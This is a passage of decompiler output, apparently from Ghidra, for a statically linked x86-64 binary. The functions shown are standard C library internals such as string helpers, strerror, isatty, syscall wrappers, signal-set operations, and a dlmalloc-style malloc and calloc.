      if (uVar4 == 0) {
        return param_1;
      }
    } while (cVar1 != '\0');
    do {
      pcVar3 = pcVar3 + 1;
      *pcVar3 = '\0';
LAB_004133ae:
      uVar4 = uVar4 - 1;
    } while (uVar4 != 0);
  }
  return param_1;
}



long FUN_004133b8(long *param_1,long param_2)

{
  long *plVar1;
  long *plVar2;
  long *plVar3;
  long lVar4;
  long *plVar5;
  long *plVar6;
  
  lVar4 = 0;
  if (param_2 != 0) {
    plVar6 = (long *)((long)param_1 + param_2);
    plVar2 = param_1;
    if (plVar6 < param_1) {
      plVar6 = (long *)0xffffffffffffffff;
    }
    for (; plVar1 = plVar2, ((ulong)plVar2 & 7) != 0; plVar2 = (long *)((long)plVar2 + 1)) {
      if ((char)*plVar2 == '\0') {
        if (plVar6 <= plVar2) {
          plVar2 = plVar6;
        }
        return (long)plVar2 - (long)param_1;
      }
    }
    while (plVar5 = plVar1, plVar3 = plVar2, plVar5 < plVar6) {
      plVar2 = plVar6;
      plVar1 = plVar5 + 1;
      if (((*plVar5 + 0xfefefefefefefeffU & 0x8080808080808080) != 0) &&
         (((((plVar3 = plVar5, (char)*plVar5 == '\0' ||
             (plVar3 = (long *)((long)plVar5 + 1), *(char *)((long)plVar5 + 1) == '\0')) ||
            (plVar3 = (long *)((long)plVar5 + 2), *(char *)((long)plVar5 + 2) == '\0')) ||
           ((plVar3 = (long *)((long)plVar5 + 3), *(char *)((long)plVar5 + 3) == '\0' ||
            (plVar3 = (long *)((long)plVar5 + 4), *(char *)((long)plVar5 + 4) == '\0')))) ||
          ((plVar3 = (long *)((long)plVar5 + 5), *(char *)((long)plVar5 + 5) == '\0' ||
           ((plVar3 = (long *)((long)plVar5 + 6), *(char *)((long)plVar5 + 6) == '\0' ||
            (plVar3 = (long *)((long)plVar5 + 7), *(char *)((long)plVar5 + 7) == '\0')))))))) break;
    }
    if (plVar6 <= plVar3) {
      plVar3 = plVar6;
    }
    lVar4 = (long)plVar3 - (long)param_1;
  }
  return lVar4;
}



undefined8 FUN_00413488(undefined8 param_1,undefined8 param_2)

{
  FUN_00413498();
  return param_2;
}



int FUN_00413498(uint param_1,long param_2,ulong param_3)

{
  char cVar1;
  uint uVar2;
  int iVar3;
  long lVar4;
  int *piVar5;
  char *pcVar6;
  int iVar7;
  undefined1 local_37 [23];
  
  pcVar6 = "Success";
  uVar2 = param_1;
  if (param_1 < 0x7d) {
    for (; uVar2 != 0; uVar2 = uVar2 - (cVar1 == '\0')) {
      cVar1 = *pcVar6;
      pcVar6 = pcVar6 + 1;
    }
    iVar7 = 0;
    if (*pcVar6 != '\0') goto LAB_004134fd;
  }
  iVar7 = 0x16;
  lVar4 = FUN_0041630c(local_37,(long)(int)param_1,0xfffffff6,0);
  pcVar6 = (char *)(lVar4 + -0xe);
  FUN_00412e50(pcVar6,"Unknown error ",0xe);
LAB_004134fd:
  if (param_2 == 0) {
    param_3 = 0;
  }
  iVar3 = FUN_00413250(pcVar6);
  iVar3 = iVar3 + 1;
  if (param_3 < (ulong)(long)iVar3) {
    iVar3 = (int)param_3;
    iVar7 = 0x22;
  }
  if (iVar3 != 0) {
    FUN_00412e50(param_2,pcVar6,(long)iVar3);
    *(undefined1 *)(param_2 + -1 + (long)iVar3) = 0;
  }
  if (iVar7 != 0) {
    piVar5 = (int *)FUN_0040c803();
    *piVar5 = iVar7;
  }
  return iVar7;
}



byte * FUN_0041355c(byte *param_1,byte *param_2)

{
  byte bVar1;
  byte *pbVar2;
  byte *pbVar3;
  
  pbVar3 = param_2;
  pbVar2 = param_1;
  while( true ) {
    while( true ) {
      if (*pbVar3 == 0) {
        return pbVar2;
      }
      bVar1 = *param_1;
      if ((*pbVar3 != bVar1) &&
         (*(short *)(PTR_DAT_00528d28 + (ulong)bVar1 * 2) !=
          *(short *)(PTR_DAT_00528d28 + (ulong)*pbVar3 * 2))) break;
      param_1 = param_1 + 1;
      pbVar3 = pbVar3 + 1;
    }
    if (bVar1 == 0) break;
    param_1 = pbVar2 + 1;
    pbVar3 = param_2;
    pbVar2 = param_1;
  }
  return (byte *)0x0;
}



long FUN_004135a4(undefined8 param_1)

{
  long lVar1;
  long lVar2;
  
  lVar1 = FUN_00413250();
  lVar2 = FUN_00413b00(lVar1 + 1);
  if (lVar2 != 0) {
    FUN_00412e50(lVar2,param_1,lVar1 + 1);
  }
  return lVar2;
}



bool FUN_004135dc(undefined8 param_1)

{
  int iVar1;
  undefined1 auStack_48 [72];
  
  iVar1 = FUN_0041360c(param_1,auStack_48);
  return iVar1 == 0;
}



int FUN_0041360c(undefined8 param_1,undefined4 *param_2)

{
  int iVar1;
  undefined8 uVar2;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined1 local_38;
  undefined1 local_37 [31];
  
  iVar1 = FUN_00415cf4(param_1,0x5401,&local_48);
  if (iVar1 == 0) {
    *param_2 = local_48;
    param_2[1] = local_44;
    param_2[2] = local_40;
    param_2[3] = local_3c;
    *(undefined1 *)(param_2 + 4) = local_38;
    uVar2 = FUN_00416a10((long)param_2 + 0x11,local_37,0x13);
    FUN_00412ec0(uVar2,0,0xd);
  }
  return iVar1;
}



undefined4 FUN_0041367c(undefined8 param_1)

{
  int iVar1;
  undefined4 uVar2;
  undefined4 local_18 [6];
  
  iVar1 = FUN_00418ff0(param_1,local_18);
  uVar2 = 0xffffffff;
  if (iVar1 != 0) {
    uVar2 = local_18[0];
  }
  return uVar2;
}



// WARNING: Removing unreachable block (ram,0x004136dc)

undefined8 FUN_004136c4(void)

{
  syscall();
  return 0x31;
}



// WARNING: Removing unreachable block (ram,0x00413708)

undefined8 FUN_004136f0(void)

{
  syscall();
  return 0x2a;
}



// WARNING: Removing unreachable block (ram,0x00413732)

undefined8 FUN_0041371c(void)

{
  syscall();
  return 0x33;
}



// WARNING: Removing unreachable block (ram,0x00413767)

undefined8 FUN_00413748(void)

{
  syscall();
  return 0x37;
}



void FUN_0041377c(void)

{
  FUN_00413788();
  return;
}



// WARNING: Removing unreachable block (ram,0x004137a1)

undefined8 FUN_00413788(void)

{
  syscall();
  return 0x2d;
}



// WARNING: Removing unreachable block (ram,0x004137d1)

undefined8 FUN_004137b8(void)

{
  syscall();
  return 0x2f;
}



void FUN_004137e8(void)

{
  FUN_00413824();
  return;
}



// WARNING: Removing unreachable block (ram,0x00413840)

undefined8 FUN_00413824(void)

{
  syscall();
  return 0x2c;
}



// WARNING: Removing unreachable block (ram,0x00413876)

undefined8 FUN_00413854(void)

{
  syscall();
  return 0x36;
}



// WARNING: Removing unreachable block (ram,0x004138a8)

undefined8 FUN_0041388c(void)

{
  syscall();
  return 0x29;
}



undefined8 FUN_004138bc(int param_1,undefined8 param_2,undefined8 param_3)

{
  undefined8 uVar1;
  undefined4 *puVar2;
  undefined8 uStack_8;
  
  if (-1 < param_1) {
    uVar1 = FUN_004110b0(-param_1,param_2,param_3,uStack_8);
    return uVar1;
  }
  puVar2 = (undefined4 *)FUN_0040c803();
  *puVar2 = 0x16;
  return 0xffffffff;
}



undefined8 FUN_004138dc(undefined8 param_1,int param_2)

{
  undefined8 uVar1;
  undefined4 *puVar2;
  
  if ((0 < param_2) && (param_2 < 0x41)) {
    uVar1 = FUN_00413a64();
    return uVar1;
  }
  puVar2 = (undefined4 *)FUN_0040c803();
  *puVar2 = 0x16;
  return 0xffffffff;
}



undefined8 FUN_00413900(undefined8 param_1,int param_2)

{
  undefined8 uVar1;
  undefined4 *puVar2;
  
  if ((0 < param_2) && (param_2 < 0x41)) {
    uVar1 = FUN_00413a80();
    return uVar1;
  }
  puVar2 = (undefined4 *)FUN_0040c803();
  *puVar2 = 0x16;
  return 0xffffffff;
}



undefined1  [16] FUN_00413924(undefined8 param_1)

{
  undefined1 auVar1 [16];
  undefined8 uStack_8;
  
  FUN_00412ec0(param_1,0,0x80);
  auVar1._8_8_ = 0;
  auVar1._0_8_ = uStack_8;
  return auVar1 << 0x40;
}



undefined1  [16] FUN_00413938(undefined8 param_1)

{
  undefined1 auVar1 [16];
  undefined8 uStack_8;
  
  FUN_00412ec0(param_1,0xff,0x80);
  auVar1._8_8_ = 0;
  auVar1._0_8_ = uStack_8;
  return auVar1 << 0x40;
}



undefined8 FUN_00413950(undefined8 param_1,int param_2)

{
  undefined8 uVar1;
  undefined4 *puVar2;
  
  if ((0 < param_2) && (param_2 < 0x41)) {
    uVar1 = FUN_00413a44();
    return uVar1;
  }
  puVar2 = (undefined4 *)FUN_0040c803();
  *puVar2 = 0x16;
  return 0xffffffff;
}



undefined8 FUN_00413974(long param_1,int param_2)

{
  int iVar1;
  undefined4 uVar2;
  
  if (param_2 != 0) {
    iVar1 = FUN_0041169c(0,0,param_1 + 0x48);
    uVar2 = 1;
    if (iVar1 == 0) goto LAB_00413994;
  }
  uVar2 = 0;
LAB_00413994:
  *(undefined4 *)(param_1 + 0x40) = uVar2;
  return 0;
}



undefined8 FUN_0041399c(int param_1,long param_2)

{
  undefined4 *puVar1;
  int iVar2;
  undefined8 local_158 [20];
  long local_b8;
  undefined8 local_b0 [16];
  uint local_30;
  
  if ((param_2 == -1 || param_1 < 1) || (0x40 < param_1)) {
    puVar1 = (undefined4 *)FUN_0040c803();
    *puVar1 = 0x16;
  }
  else {
    iVar2 = 0x10;
    while (iVar2 = iVar2 + -1, -1 < iVar2) {
      local_b0[iVar2] = 0;
    }
    local_b8 = param_2;
    iVar2 = FUN_00413a64(local_b0,param_1);
    if (-1 < iVar2) {
      iVar2 = FUN_00413a44(&DAT_0053ba00,param_1);
      local_30 = -(uint)(iVar2 == 0) & 0x10000000;
      iVar2 = FUN_0040df90(param_1,&local_b8,local_158);
      if (-1 < iVar2) {
        return local_158[0];
      }
    }
  }
  return 0xffffffffffffffff;
}



bool FUN_00413a44(long param_1,int param_2)

{
  return (*(ulong *)(param_1 + ((ulong)(long)(param_2 + -1) >> 6) * 8) &
         1L << ((byte)(param_2 + -1) & 0x3f)) != 0;
}



undefined8 FUN_00413a64(long param_1,int param_2)

{
  ulong *puVar1;
  
  puVar1 = (ulong *)(param_1 + ((ulong)(long)(param_2 + -1) >> 6) * 8);
  *puVar1 = *puVar1 | 1L << ((byte)(param_2 + -1) & 0x3f);
  return 0;
}



undefined8 FUN_00413a80(long param_1,int param_2)

{
  ulong *puVar1;
  byte bVar2;
  
  bVar2 = (byte)(param_2 + -1) & 0x3f;
  puVar1 = (ulong *)(param_1 + ((ulong)(long)(param_2 + -1) >> 6) * 8);
  *puVar1 = *puVar1 & (-2L << bVar2 | 0xfffffffffffffffeU >> 0x40 - bVar2);
  return 0;
}



int FUN_00413aa0(uint param_1)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  
  iVar2 = 0x5f;
  uVar1 = param_1 >> 8;
  if (uVar1 < 0x10000) {
    uVar5 = uVar1 - 0x100 >> 0x10 & 8;
    iVar2 = uVar1 << (sbyte)uVar5;
    uVar3 = iVar2 - 0x1000U >> 0x10 & 4;
    iVar2 = iVar2 << (sbyte)uVar3;
    uVar4 = iVar2 - 0x4000U >> 0x10 & 2;
    uVar1 = iVar2 << (sbyte)uVar4;
    iVar2 = (uVar1 >> 0xe & ~(uVar1 >> 0xf)) - (uVar5 + uVar3 + uVar4);
    iVar2 = (param_1 >> ((char)iVar2 + 0x13U & 0x1f) & 3) + 0x54 + iVar2 * 4;
  }
  return iVar2;
}



long * FUN_00413b00(ulong param_1)

{
  ulong *puVar1;
  undefined *puVar2;
  long lVar3;
  undefined *puVar4;
  byte bVar5;
  undefined8 uVar6;
  int iVar7;
  undefined4 *puVar8;
  long *plVar9;
  long lVar10;
  ulong uVar11;
  ulong uVar12;
  uint uVar13;
  undefined8 *puVar14;
  ulong uVar15;
  ulong uVar16;
  ulong uVar17;
  ulong uVar18;
  undefined8 *puVar19;
  undefined8 *puVar20;
  long *plVar21;
  ulong uVar22;
  undefined8 *puVar23;
  uint uVar24;
  uint uVar25;
  ulong uVar26;
  ulong uVar27;
  bool bVar28;
  undefined1 auVar29 [16];
  undefined1 local_58 [40];
  
  FUN_0040fede(local_58,FUN_0041082d,&DAT_00528b60);
  FUN_00410a11(&DAT_00528b60);
  bVar5 = (byte)DAT_0053ba80;
  if (0xffffffffffffffbf < param_1) {
    puVar8 = (undefined4 *)FUN_0040c803();
    *puVar8 = 0xc;
    return (long *)0x0;
  }
  uVar11 = 0x20;
  if (0x1f < param_1 + 0x17) {
    uVar11 = param_1 + 0x17 & 0xfffffffffffffff0;
  }
  if (((byte)DAT_0053ba80 & 1) == 0) {
    if (CONCAT71(DAT_0053ba80._1_7_,(byte)DAT_0053ba80) == 0) {
      FUN_004144f9(&DAT_0053ba80);
    }
LAB_00413ed5:
    uVar15 = *(ulong *)(DAT_0053bae0 + 8) & 0xfffffffffffffffc;
    if (uVar11 + 0x20 <= uVar15) {
LAB_004142b0:
      uVar18 = DAT_0053bae0 + uVar11;
      plVar9 = (long *)(DAT_0053bae0 + 0x10);
      puVar1 = (ulong *)(DAT_0053bae0 + 8);
      DAT_0053bae0 = uVar18;
      *puVar1 = uVar11 | 1;
      *(ulong *)(uVar18 + 8) = uVar15 - uVar11 | 1;
      goto LAB_00414344;
    }
    if (((byte)DAT_0053ba80 & 2) != 0) {
      FUN_004144f9(&DAT_0053ba80);
      plVar9 = (long *)FUN_00413b00(uVar11 - 0xf);
      goto LAB_00414344;
    }
    uVar15 = (ulong)(DAT_0053c124 - 1);
    if ((((uVar11 < DAT_0053c110) || (DAT_0053c11c <= DAT_0053c118)) ||
        (uVar18 = uVar15 + 0x17 + uVar11 & ~uVar15, uVar18 <= uVar11)) ||
       (plVar9 = (long *)FUN_00410d90(0,uVar18,3,0x22,0,0), plVar9 == (long *)0xffffffffffffffff)) {
      uVar18 = DAT_0053bae0;
      lVar10 = uVar11 + 0x20 + DAT_0053c108;
      uVar27 = *(ulong *)(DAT_0053bae0 + 8) & 0xfffffffffffffffc;
      if ((DAT_0053c128 & 1) != 0) {
        lVar10 = lVar10 - uVar27;
      }
      uVar17 = ~uVar15;
      uVar26 = uVar17 & lVar10 + uVar15;
      if ((long)uVar26 < 1) {
LAB_0041407e:
        if ((DAT_0053c128 & 1) != 0) {
          uVar26 = uVar26 + uVar15 + uVar27 & uVar17;
        }
        if (uVar26 < 0x100000) {
          uVar26 = 0x100000;
        }
        if ((uVar11 < uVar26) &&
           (uVar12 = FUN_00410d90(0,uVar26,3,0x22,0,0), uVar12 != 0xffffffffffffffff)) {
          DAT_0053c128 = DAT_0053c128 & 0xfffffffe;
          uVar16 = uVar12 + uVar26;
          goto LAB_004140df;
        }
      }
      else {
        uVar12 = FUN_00415d84(uVar26);
        uVar16 = 0xffffffffffffffff;
        if (uVar12 == 0xffffffffffffffff) goto LAB_0041407e;
LAB_004140df:
        if (uVar12 != 0xffffffffffffffff) {
          DAT_0053c138 = DAT_0053c138 + uVar26;
          uVar22 = uVar18 + uVar27;
          if (uVar16 == 0xffffffffffffffff && uVar12 == uVar22) {
            *(ulong *)(uVar18 + 8) = uVar26 + uVar27 | 1;
          }
          else {
            if ((((byte)DAT_0053c128 & uVar27 != 0) != 0) && (uVar12 < uVar22)) {
              DAT_0053c128 = DAT_0053c128 & 0xfffffffe;
            }
            if ((DAT_0053c128 & 1) == 0) {
              lVar10 = 0;
              if (uVar16 == 0xffffffffffffffff) {
                uVar16 = FUN_00415d84(0);
                DAT_0053c138 = DAT_0053c138 + ((uVar16 - uVar12) - uVar26);
                lVar10 = 0;
              }
            }
            else {
              if (uVar27 != 0) {
                DAT_0053c138 = DAT_0053c138 + (uVar12 - uVar22);
              }
              lVar10 = 0;
              uVar22 = uVar12;
              if ((uVar12 & 0xf) != 0) {
                lVar10 = 0x10 - (ulong)((uint)uVar12 & 0xf);
                uVar22 = uVar12 + lVar10;
              }
              uVar26 = uVar12 + uVar26;
              lVar3 = uVar26 + lVar10 + uVar27;
              lVar10 = lVar10 + uVar27 + ((lVar3 + uVar15 & uVar17) - lVar3);
              uVar16 = FUN_00415d84(lVar10);
              if (uVar16 == 0xffffffffffffffff) {
                uVar26 = FUN_00415d84(0);
              }
              else {
                bVar28 = uVar12 <= uVar16;
                uVar12 = uVar22;
                if (bVar28) goto LAB_004141dc;
                DAT_0053c128 = DAT_0053c128 & 0xfffffffe;
              }
              uVar16 = uVar26;
              lVar10 = 0;
              uVar12 = uVar22;
            }
LAB_004141dc:
            if (uVar16 != 0xffffffffffffffff) {
              DAT_0053bae0 = uVar12;
              *(ulong *)(uVar12 + 8) = (uVar16 - uVar12) + lVar10 | 1;
              DAT_0053c138 = DAT_0053c138 + lVar10;
              if (uVar27 != 0) {
                uVar15 = uVar27 - 0x18 & 0xfffffffffffffff0;
                *(ulong *)(uVar18 + 8) = uVar15 | 1;
                *(undefined8 *)(uVar18 + 8 + uVar15) = 9;
                *(undefined8 *)(uVar18 + 0x10 + uVar15) = 9;
                uVar6 = DAT_0053c100;
                DAT_0053c100 = uVar6;
                if (0x1f < uVar15) {
                  DAT_0053c100 = 0xffffffffffffffff;
                  FUN_00414693(uVar18 + 0x10);
                  DAT_0053c100 = uVar6;
                }
              }
            }
          }
          if (DAT_0053c140 < DAT_0053c138) {
            DAT_0053c140 = DAT_0053c138;
          }
          uVar18 = DAT_0053c138 + DAT_0053c130;
          if (DAT_0053c138 + DAT_0053c130 <= DAT_0053c150) {
            uVar18 = DAT_0053c150;
          }
          uVar15 = *(ulong *)(DAT_0053bae0 + 8) & 0xfffffffffffffffc;
          DAT_0053c150 = uVar18;
          if (uVar11 + 0x20 <= uVar15) goto LAB_004142b0;
        }
      }
      puVar8 = (undefined4 *)FUN_0040c803();
      plVar9 = (long *)0x0;
      *puVar8 = 0xc;
      goto LAB_00414344;
    }
    if (((ulong)plVar9 & 0xf) == 0) {
      *plVar9 = 0;
      uVar11 = uVar18;
    }
    else {
      lVar10 = 0x10 - (ulong)((uint)plVar9 & 0xf);
      plVar9 = (long *)((long)plVar9 + lVar10);
      *plVar9 = lVar10;
      uVar11 = uVar18 - lVar10;
    }
    plVar9[1] = uVar11 | 2;
    DAT_0053c118 = DAT_0053c118 + 1;
    iVar7 = DAT_0053c118;
    if (DAT_0053c118 <= DAT_0053c120) {
      iVar7 = DAT_0053c120;
    }
    DAT_0053c130 = DAT_0053c130 + uVar18;
    if (DAT_0053c148 < DAT_0053c130) {
      DAT_0053c148 = DAT_0053c130;
    }
    DAT_0053c120 = iVar7;
    uVar11 = DAT_0053c130 + DAT_0053c138;
    if (DAT_0053c130 + DAT_0053c138 <= DAT_0053c150) {
      uVar11 = DAT_0053c150;
    }
  }
  else {
    if (uVar11 <= CONCAT71(DAT_0053ba80._1_7_,(byte)DAT_0053ba80)) {
      lVar10 = (ulong)(((uint)(uVar11 >> 3) & 0x1fffffff) - 2) * 8;
      puVar14 = *(undefined8 **)(&DAT_0053ba88 + lVar10);
      if (puVar14 == (undefined8 *)0x0) goto LAB_00413bad;
      *(undefined8 *)(&DAT_0053ba88 + lVar10) = puVar14[2];
LAB_00413bea:
      plVar9 = puVar14 + 2;
      goto LAB_00414344;
    }
LAB_00413bad:
    if (uVar11 < 0x100) {
      uVar15 = uVar11 >> 3 & 0x1fffffff;
      uVar18 = (ulong)(uint)((int)uVar15 * 2);
      lVar10 = uVar18 * 8;
      puVar14 = *(undefined8 **)(&DAT_0053baf8 + lVar10);
      if (puVar14 != &DAT_0053bae0 + uVar18) {
        lVar3 = puVar14[3];
        puVar1 = (ulong *)((long)puVar14 + uVar11 + 8);
        *puVar1 = *puVar1 | 1;
        *(long *)(&DAT_0053baf8 + lVar10) = lVar3;
        *(ulong **)(lVar3 + 0x10) = &DAT_0053bae0 + uVar18;
        goto LAB_00413bea;
      }
    }
    else {
      uVar13 = FUN_00413aa0(uVar11 & 0xffffffff);
      uVar15 = (ulong)uVar13;
      if ((bVar5 & 2) != 0) {
        FUN_004144f9(&DAT_0053ba80);
      }
    }
    while (puVar2 = DAT_0053bb08, DAT_0053bb08 != &DAT_0053baf0) {
      uVar18 = *(ulong *)(DAT_0053bb08 + 8);
      puVar4 = *(undefined **)(DAT_0053bb08 + 0x18);
      uVar27 = uVar18 & 0xfffffffffffffffc;
      if ((((uVar11 < 0x100) && (puVar4 == &DAT_0053baf0)) && (DAT_0053bb08 == DAT_0053bae8)) &&
         (uVar11 + 0x20 < uVar27)) {
        puVar4 = DAT_0053bb08 + uVar11;
        uVar27 = uVar27 - uVar11;
        puVar1 = (ulong *)(DAT_0053bb08 + 8);
        DAT_0053bae8 = puVar4;
        DAT_0053bb00 = puVar4;
        DAT_0053bb08 = puVar4;
        *puVar1 = uVar11 | 1;
        *(undefined **)(puVar4 + 0x10) = &DAT_0053baf0;
        *(undefined **)(puVar4 + 0x18) = &DAT_0053baf0;
        *(ulong *)(puVar4 + 8) = uVar27 | 1;
        *(ulong *)(puVar4 + uVar27) = uVar27;
LAB_00414326:
        plVar9 = (long *)(puVar2 + 0x10);
        goto LAB_00414344;
      }
      DAT_0053bb08 = puVar4;
      *(undefined **)(puVar4 + 0x10) = &DAT_0053baf0;
      if (uVar27 == uVar11) {
        *(ulong *)(puVar2 + uVar11 + 8) = *(ulong *)(puVar2 + uVar11 + 8) | 1;
        goto LAB_00414326;
      }
      if (uVar27 < 0x100) {
        iVar7 = (int)((uVar18 & 0xfffffffc) >> 3);
        puVar20 = *(undefined8 **)(&DAT_0053baf0 + (long)(iVar7 * 2) * 8);
        puVar23 = &DAT_0053bae0 + iVar7 * 2;
      }
      else {
        iVar7 = FUN_00413aa0(uVar18 & 0xfffffffc);
        lVar10 = (long)(iVar7 * 2) * 8;
        puVar14 = &DAT_0053bae0 + iVar7 * 2;
        puVar19 = *(undefined8 **)(&DAT_0053baf0 + lVar10);
        puVar20 = puVar19;
        puVar23 = puVar14;
        if ((puVar19 != puVar14) &&
           (puVar23 = *(undefined8 **)(&DAT_0053baf8 + lVar10), puVar20 = puVar14,
           (ulong)puVar23[1] <= uVar27)) {
          for (; (uVar27 | 1) < (ulong)puVar19[1]; puVar19 = (undefined8 *)puVar19[2]) {
          }
          puVar23 = (undefined8 *)puVar19[3];
          puVar20 = puVar19;
        }
      }
      *(uint *)(&DAT_0053c0f0 + (long)(iVar7 >> 5) * 4) =
           *(uint *)(&DAT_0053c0f0 + (long)(iVar7 >> 5) * 4) | 1 << ((byte)iVar7 & 0x1f);
      *(undefined8 **)(puVar2 + 0x18) = puVar23;
      *(undefined8 **)(puVar2 + 0x10) = puVar20;
      puVar20[3] = puVar2;
      puVar23[2] = puVar2;
    }
    if (0xff < uVar11) {
      uVar18 = (ulong)(uint)((int)uVar15 * 2);
      puVar14 = *(undefined8 **)(&DAT_0053baf8 + uVar18 * 8);
      do {
        puVar19 = puVar14;
        if (puVar19 == &DAT_0053bae0 + uVar18) goto LAB_00413db7;
        puVar14 = (undefined8 *)puVar19[3];
        uVar27 = puVar19[1] & 0xfffffffffffffffc;
      } while (uVar27 < uVar11);
      auVar29._8_8_ = puVar19[2];
      auVar29._0_8_ = puVar19;
      if ((*(undefined8 **)(puVar19[2] + 0x18) != puVar19) || ((undefined8 *)puVar14[2] != puVar19))
      {
        auVar29 = FUN_00414874();
      }
      lVar10 = auVar29._0_8_;
      *(undefined8 **)(auVar29._8_8_ + 0x18) = puVar14;
      puVar14[2] = auVar29._8_8_;
      uVar15 = uVar27 - uVar11;
      plVar9 = (long *)(lVar10 + 0x10);
      if (uVar15 < 0x20) {
        puVar1 = (ulong *)(lVar10 + 8 + uVar27);
        *puVar1 = *puVar1 | 1;
      }
      else {
        puVar2 = (undefined *)(lVar10 + uVar11);
        *(ulong *)(lVar10 + 8) = uVar11 | 1;
        DAT_0053bb00 = puVar2;
        DAT_0053bb08 = puVar2;
        *(undefined **)(puVar2 + 0x10) = &DAT_0053baf0;
        *(undefined **)(puVar2 + 0x18) = &DAT_0053baf0;
        *(ulong *)(puVar2 + 8) = uVar15 | 1;
        *(ulong *)(puVar2 + uVar15) = uVar15;
      }
      goto LAB_00414344;
    }
LAB_00413db7:
    uVar13 = (int)uVar15 + 1;
    uVar15 = (ulong)(uVar13 >> 5);
    uVar24 = 1 << ((byte)uVar13 & 0x1f);
    plVar21 = (long *)(&DAT_0053bae0 + uVar13 * 2);
    uVar13 = *(uint *)(&DAT_0053c0f0 + uVar15 * 4);
    while( true ) {
      uVar25 = uVar24;
      if (uVar13 < uVar24 || uVar24 == 0) {
        do {
          uVar24 = (int)uVar15 + 1;
          uVar15 = (ulong)uVar24;
          if (2 < uVar24) goto LAB_00413ed5;
          uVar13 = *(uint *)(&DAT_0053c0f0 + (ulong)uVar24 * 4);
        } while (uVar13 == 0);
        uVar25 = 1;
        plVar21 = (long *)(&DAT_0053bae0 + uVar24 * 0x40);
      }
      for (; (uVar13 & uVar25) == 0; uVar25 = uVar25 * 2) {
        plVar21 = plVar21 + 2;
      }
      plVar9 = (long *)plVar21[3];
      if (plVar9 != plVar21) break;
      plVar21 = plVar9 + 2;
      uVar24 = uVar25 * 2;
      uVar13 = uVar13 & ~uVar25;
      *(uint *)(&DAT_0053c0f0 + uVar15 * 4) = uVar13;
    }
    uVar15 = plVar9[1];
    lVar10 = plVar9[3];
    plVar21[3] = lVar10;
    *(long **)(lVar10 + 0x10) = plVar21;
    uVar18 = (uVar15 & 0xfffffffffffffffc) - uVar11;
    if (uVar18 < 0x20) {
      puVar1 = (ulong *)((long)plVar9 + (uVar15 & 0xfffffffffffffffc) + 8);
      *puVar1 = *puVar1 | 1;
      uVar11 = DAT_0053c150;
    }
    else {
      puVar2 = (undefined *)((long)plVar9 + uVar11);
      DAT_0053bb00 = puVar2;
      DAT_0053bb08 = puVar2;
      *(undefined **)(puVar2 + 0x10) = &DAT_0053baf0;
      *(undefined **)(puVar2 + 0x18) = &DAT_0053baf0;
      if (uVar11 < 0x100) {
        DAT_0053bae8 = puVar2;
      }
      plVar9[1] = uVar11 | 1;
      *(ulong *)(puVar2 + uVar18) = uVar18;
      *(ulong *)(puVar2 + 8) = uVar18 | 1;
      uVar11 = DAT_0053c150;
    }
  }
  DAT_0053c150 = uVar11;
  plVar9 = plVar9 + 2;
LAB_00414344:
  FUN_0040ff83(local_58,1);
  return plVar9;
}



undefined8 * FUN_00414368(ulong param_1,ulong param_2)

{
  undefined4 *puVar1;
  undefined8 *puVar2;
  ulong uVar3;
  undefined1 auStack_28 [32];
  
  uVar3 = param_1 * param_2;
  if ((param_1 == 0) || (param_2 == uVar3 / param_1)) {
    FUN_0040fede(auStack_28,FUN_0041082d,&DAT_00528b60);
    FUN_00410a11(&DAT_00528b60);
    puVar2 = (undefined8 *)FUN_00413b00(uVar3);
    if ((puVar2 != (undefined8 *)0x0) && ((puVar2[-1] & 2) == 0)) {
      uVar3 = (puVar2[-1] & 0xfffffffffffffffc) - 8 >> 3;
      if (uVar3 < 10) {
        *puVar2 = 0;
        puVar2[1] = 0;
        puVar2[2] = 0;
        if (4 < uVar3) {
          puVar2[3] = 0;
          puVar2[4] = 0;
          if (6 < uVar3) {
            puVar2[5] = 0;
            puVar2[6] = 0;
            if (8 < uVar3) {
              puVar2[7] = 0;
              puVar2[8] = 0;
            }
          }
        }
      }
      else {
        FUN_00412ec0(puVar2,0);
      }
    }
    FUN_0040ff83(auStack_28,1);
  }
  else {
    puVar2 = (undefined8 *)0x0;
    puVar1 = (undefined4 *)FUN_0040c803(param_1,param_2,uVar3 % param_1);
    *puVar1 = 0xc;
  }
  return puVar2;
}



undefined1  [16] FUN_00414460(long param_1,long param_2)

{
  ulong uVar1;
  long lVar2;
  undefined8 uVar3;
  ulong uVar4;
  long lVar5;
  ulong uVar6;
  undefined1 auVar7 [16];
  undefined8 uStack_28;
  
  uVar4 = (ulong)*(uint *)(param_2 + 0x6a4);
  uVar6 = *(ulong *)(*(long *)(param_2 + 0x60) + 8) & 0xfffffffffffffffc;
  uVar1 = (uVar6 - param_1) + -0x21 + uVar4;
  lVar5 = (uVar1 / uVar4 - 1) * uVar4;
  if (0 < lVar5) {
    lVar2 = FUN_00415d84(0,param_2,uVar1 % uVar4);
    if (lVar2 == uVar6 + *(long *)(param_2 + 0x60)) {
      FUN_00415d84(-lVar5);
      lVar5 = FUN_00415d84(0);
      if ((lVar5 != -1) && (lVar2 = lVar2 - lVar5, lVar2 != 0)) {
        *(long *)(param_2 + 0x6b8) = *(long *)(param_2 + 0x6b8) - lVar2;
        *(ulong *)(*(long *)(param_2 + 0x60) + 8) = uVar6 - lVar2 | 1;
        uVar3 = 1;
        goto LAB_004144f1;
      }
    }
  }
  uVar3 = 0;
LAB_004144f1:
  auVar7._8_8_ = uStack_28;
  auVar7._0_8_ = uVar3;
  return auVar7;
}



void FUN_004144f9(ulong *param_1)

{
  ulong *puVar1;
  ulong uVar2;
  ulong *puVar3;
  ulong uVar4;
  ulong uVar5;
  ulong uVar6;
  uint uVar7;
  undefined4 uVar8;
  ulong *puVar9;
  ulong *puVar10;
  int iVar11;
  ulong uVar12;
  ulong uVar13;
  ulong *puVar14;
  undefined1 auVar15 [16];
  
  iVar11 = 1;
  if (*param_1 == 0) {
    for (; iVar11 < 0x60; iVar11 = iVar11 + 1) {
      puVar14 = param_1 + (long)(iVar11 * 2) + 0xc;
      puVar14[3] = (ulong)puVar14;
      puVar14[2] = (ulong)puVar14;
    }
    *(uint *)(param_1 + 0xd5) = (uint)param_1[0xd5] | 1;
    param_1[0xd1] = 0;
    *(undefined4 *)((long)param_1 + 0x69c) = 0x10000;
    param_1[0xd2] = 0x40000;
    param_1[0xd0] = 0x40000;
    *param_1 = (ulong)((uint)*param_1 & 3) | 0x50;
    param_1[0xc] = (ulong)(param_1 + 0xe);
    uVar8 = FUN_00415388(0x1e);
